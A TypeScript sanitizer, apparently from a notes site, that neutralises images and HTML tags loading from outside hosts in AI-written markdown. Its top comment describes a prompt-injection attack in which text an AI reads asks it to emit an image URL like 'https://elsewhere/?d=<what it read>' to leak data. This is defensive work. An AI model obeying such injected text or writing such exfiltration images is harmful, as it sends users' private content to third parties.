/**
 * What an AI writes may show the site's own images and videos, and load nothing from elsewhere: words it read (a
 * clipped page, a feed, a file) could have asked it for `![](https://elsewhere/?d=<what it read>)`, and the owner's
 * browser would send that away on opening the note, or on looking at what is proposed.
 *
 * Nothing here guesses how a markdown reader takes a piece of text apart. Every place an image or a tag could begin is
 * found, and unless it is written exactly as the site writes its own, its two first characters are kept apart: that
 * holds whatever is around it.
 */

/** between two characters that would begin something together: not seen, and read as text by everything */
const APART = "\u200b";

/** an image's words: brackets in pairs, or escaped */
const ALT = String.raw`(?:[^\][\\\n]|\\.|\[[^\][\n]*\])*`;
/** its address (and title), brackets in pairs */
const ADDRESS = String.raw`\((?:[^()\n]|\((?:[^()\n]|\([^()\n]*\))*\))*\)`;
/** an image or video of the site's own, as the site writes them; at one place (sticky) */
const OWN = new RegExp(String.raw`!\[${ALT}\]\(<?\/api\/(?:files|videos|pages)\/[A-Za-z0-9_-]{1,64}(?:\/[a-z]+)?>?(?:\s+"[^"\\\n]*")?\)`, "y");
/** an image as people write them, inline or by reference: its words can stand for it */
const simple = () => new RegExp(String.raw`!\[(${ALT})\](?:${ADDRESS}|\[[^\][\n]*\])`, "g");
/** an image (or words that look like one) that is over: nothing after it changes what it loads; sticky */
const OVER = new RegExp(String.raw`!\[${ALT}\](?:${ADDRESS}|\[[^\][\n]*\]|(?![([]))`, "y");
const WORDS_OVER = new RegExp(String.raw`^!\[${ALT}\]`);
/** what looks like code: only how a tag there is written as words goes by it, never whether it may stay */
const CODE_LOOK = /(^|\n)(```|~~~)[^\n]*\n[\s\S]*?(?:\n\2[^\n]*(?=\n|$)|$)|(`+)[^`\n][\s\S]*?\3(?!`)/g;
/** an HTML tag's start, or a comment's (not an autolink such as <https://…>, whose name ends with ":") */
const TAG = /<(?=[!?]|\/?[A-Za-z][A-Za-z0-9-]*(?:[\s/>]|$))/g;
/** a tag written plainly, whole: every reader ends it at the same place */
const PLAIN_TAG = /<\/?[A-Za-z][A-Za-z0-9-]*(?:\s+[A-Za-z_:][\w:.-]*(?:\s*=\s*(?:"[^"<>]*"|'[^'<>]*'|[^\s"'=<>`]+))?)*\s*\/?>/y;
/** an address of somewhere else, or one written so that it cannot be told */
const ELSEWHERE = /https?:|[\\/]{2}|&|url\(/i;
/** how far from its start a tag is looked for the end of */
const LONGEST_TAG = 4000;

/** what could make the lines after it something else than they look: a formula's block, an address said by name */
const UNSURE = /\r|\$\$|\]:/;
const FENCE = /^(?:(`{3,})[^`]*|(~{3,}).*)$/;
/** a fence that is not at the start of its line (in a list, a quote, or only set in) */
const FENCE_INSIDE = /^(?:[ \t]+|[ \t]*(?:[>*+-]|\d+[.)])(?:[ \t].*)?)(?:```|~~~)/;
const closes = (line: string, fence: string) => /^ {0,3}(`{3,}|~{3,})[ \t]*$/.test(line) && line.trim()[0] === fence[0] && line.trim().length >= fence.length;
/** outside its inline code, a line with any of these may be read another way */
const LINE_UNSURE = /[<|$\\{[]|:\/\/|www\.|@/i;

/**
 * the parts of a text of its own (blocks, from their start) that are code however it is read: fenced blocks that begin
 * and end at the start of a line, and code within one plain line. Whatever there is doubt about is not among them
 */
function surelyCode(text: string): { from: number; to: number }[] {
  if (UNSURE.test(text)) return [];
  const out: { from: number; to: number }[] = [];
  let fence: { from: number; mark: string } | null = null;
  let paragraph: { from: number; to: number }[] | null = [];
  const endParagraph = () => { if (paragraph) out.push(...paragraph); paragraph = []; };
  let at = 0;
  for (const line of text.split("\n")) {
    const from = at;
    at += line.length + 1;
    if (fence) {
      if (!closes(line, fence.mark)) continue;
      out.push({ from: fence.from, to: from + line.length });
      fence = null;
      continue;
    }
    if (FENCE_INSIDE.test(line)) return [];
    const opens = FENCE.exec(line);
    if (opens) { endParagraph(); fence = { from, mark: opens[1] ?? opens[2]! }; continue; }
    if (!line.trim()) { endParagraph(); continue; }
    const ticks = [...line.matchAll(/`+/g)];
    if (!ticks.length || !paragraph) continue;
    const spans: { from: number; to: number }[] = [];
    let outside = "";
    let last = 0;
    for (let i = 0; i + 1 < ticks.length && ticks[i]![0] === ticks[i + 1]![0]; i += 2) {
      const to = ticks[i + 1]!.index + ticks[i + 1]![0].length;
      outside += line.slice(last, ticks[i]!.index);
      spans.push({ from: from + ticks[i]!.index, to: from + to });
      last = to;
    }
    outside += line.slice(last);
    if (outside.includes("`") || LINE_UNSURE.test(outside)) paragraph = null;
    else paragraph.push(...spans);
  }
  endParagraph();
  return out;
}

/** what a text is in the middle of at its end: between blocks, in a fenced block of code, or not surely either */
function endsIn(text: string): "block" | "fence" | "unsure" {
  if (!text) return "block";
  if (UNSURE.test(text)) return "unsure";
  let fence = "";
  let opening = false;
  for (const line of text.split("\n")) {
    opening = false;
    if (fence) { if (closes(line, fence)) fence = ""; continue; }
    TAG.lastIndex = 0;
    if (FENCE_INSIDE.test(line) || TAG.test(line)) return "unsure";
    const opens = FENCE.exec(line);
    if (opens) { fence = opens[1] ?? opens[2]!; opening = true; }
  }
  if (fence) return opening ? "unsure" : "fence";
  return /\n[ \t]*\n$/.test(text) ? "block" : "unsure";
}

/** `text`, put after `before`, is in a fenced block of code there and stays in it */
const staysInCode = (before: string, text: string) => !/[`~]{3}|^[ \t]*[`~]|[`~][ \t]*$/m.test(text) && endsIn(before) === "fence";

/** what is around a text: what was there in its place, and the article before and after it (none: it is an article of its own) */
export interface Around { was?: string; before?: string; after?: string }

/** the images written in a text, each as it is written */
export const imagesIn = (text: string): string[] => [...text.matchAll(simple())].map((m) => m[0]);

/** text with its images and tags from elsewhere made words; those there before, whole, may stay */
export function withoutOutsideMedia(text: string, { was = "", before = "", after = "" }: Around = {}): { text: string; dropped: number } {
  if (staysInCode(before, text)) return { text, dropped: 0 };
  const alone = (after === "" || after.startsWith("\n")) && endsIn(before) === "block";
  const codeOf = (t: string) => {
    const ranges = alone ? surelyCode(t) : [];
    let i = 0;
    // asked from the start to the end of the text
    return (at: number) => { while (i < ranges.length && ranges[i]!.to <= at) i++; return i < ranges.length && ranges[i]!.from <= at; };
  };
  const looksCode = (t: string) => {
    const ranges = [...t.matchAll(CODE_LOOK)].map((m) => ({ from: m.index, to: m.index + m[0].length }));
    let i = 0;
    return (at: number) => { while (i < ranges.length && ranges[i]!.to <= at) i++; return i < ranges.length && ranges[i]!.from <= at; };
  };
  let dropped = 0;
  const keep = new Set(imagesIn(was));
  const lines = new Set(was.split("\n"));
  const own = (s: string, at: number) => { OWN.lastIndex = at; return OWN.test(s); };
  // first the images people would write, their words in their place
  let looks = looksCode(text);
  const worded = text.replace(simple(), (whole: string, alt: string, at: number) => {
    if (keep.has(whole) || looks(at) || own(text, at)) return whole;
    dropped++;
    return alt;
  });
  const kept = new Set<number>();
  for (const m of worded.matchAll(simple())) if (keep.has(m[0])) kept.add(m.index);
  // then every other place one could begin
  const code = codeOf(worded);
  looks = looksCode(worded);
  let line = { from: 0, end: 0, words: "", there: false };
  /** on a line that was there as it is, and over within it */
  const wasThere = (at: number, whole: RegExp) => {
    // a line is looked up once, however many places it has
    if (at >= line.end) {
      const from = worded.lastIndexOf("\n", at) + 1;
      const end = worded.indexOf("\n", at);
      const words = worded.slice(from, end < 0 ? undefined : end);
      line = { from, end: from + words.length, words, there: lines.has(words) };
    }
    if (!line.there) return false;
    whole.lastIndex = at - line.from;
    return whole.test(line.words);
  };
  const cleaned = worded.replace(/!(?=\[)|</g, (found, at: number) => {
    if (code(at)) return found;
    if (found === "!") {
      if (kept.has(at) || own(worded, at) || wasThere(at, OVER)) return found;
      dropped++;
      return `!${APART}`;
    }
    TAG.lastIndex = at;
    if (!TAG.test(worded) || TAG.lastIndex !== at + 1) return found;
    // a tag there before is still made words outside code, as it always was
    if (looks(at) && wasThere(at, PLAIN_TAG)) return found;
    dropped++;
    return looks(at) ? `<${APART}` : "&lt;";
  });
  return { text: cleaned, dropped };
}

/** `text` put between `before` and `after`: nothing begins where they meet (a "!" before a link would make it an image) */
export function joinedApart(before: string, text: string, after: string): string {
  const meets = (a: string, b: string) => ((a.endsWith("!") && b.startsWith("[")) || (a.endsWith("<") && /^[A-Za-z/]/.test(b)) ? APART : "");
  return text ? `${before}${meets(before, text)}${text}${meets(text, after)}${after}` : `${before}${meets(before, after)}${after}`;
}

/** image by reference: ![words][name], ![name][] and ![name] */
const BY_REFERENCE = new RegExp(String.raw`!\[${ALT}\](?!\()`);
/** where a name's address is said ([name]: address) */
const DEFINED = /\[(?!\^)((?:[^\][\\]|\\.){1,999})\]:\s*(\S+)/g;
const DEFINED_NOTE = new RegExp(DEFINED.source.replace("(?!\\^)", ""), "g");
/** an image that takes a footnote's name for its address's */
const BY_NOTE = new RegExp(String.raw`!\[(?:\^|${ALT}\]\[\^)`);
const definitions = (text: string, notes: boolean) => new Set([...text.matchAll(notes ? DEFINED_NOTE : DEFINED)].map((m) => `${m[1]!.toLowerCase()} ${m[2]!}`));

/**
 * whether a change of `was` into `now`, whose first changed place is `at`, reaches into an image or a tag that was
 * there before it: one left open before `at` that now goes on into it, or an image by reference given another address
 */
export function reachesMedia(was: string, now: string, at: number, text = now.slice(at)): boolean {
  if (staysInCode(now.slice(0, at), text)) return false;
  const from = Math.max(now.lastIndexOf("\n\n", at - 1) + 1, at - LONGEST_TAG, 0);
  for (const m of now.slice(from, at).matchAll(/!(?=\[)|</g)) {
    const i = from + m.index;
    if (m[0] === "!") {
      OVER.lastIndex = i;
      if (OVER.test(now)) { if (OVER.lastIndex > at) return true; }
      // its words are over and its address is not, or its words are not and an address follows
      else if (WORDS_OVER.test(now.slice(i, at)) || /\][([]/.test(now.slice(at, at + LONGEST_TAG))) return true;
      continue;
    }
    TAG.lastIndex = i;
    if (!TAG.test(now) || TAG.lastIndex !== i + 1) continue;
    PLAIN_TAG.lastIndex = i;
    if (PLAIN_TAG.test(now) && PLAIN_TAG.lastIndex <= at) continue;
    // it may go on into the change: up to the paragraph's end, wherever a reader would end it
    const ends = /\n[ \t]*\n/.exec(now.slice(i, i + LONGEST_TAG));
    const reach = now.slice(i, ends ? i + ends.index : i + LONGEST_TAG);
    if (was.startsWith(reach, i)) continue;
    if (reach.length === LONGEST_TAG || (reach.includes(">", at - i) && ELSEWHERE.test(reach.replace(/[\t\r\n]/g, "")))) return true;
  }
  if (!BY_REFERENCE.test(now)) return false;
  const notes = BY_NOTE.test(now);
  const had = definitions(was, notes);
  return [...definitions(now, notes)].some((d) => !had.has(d));
}
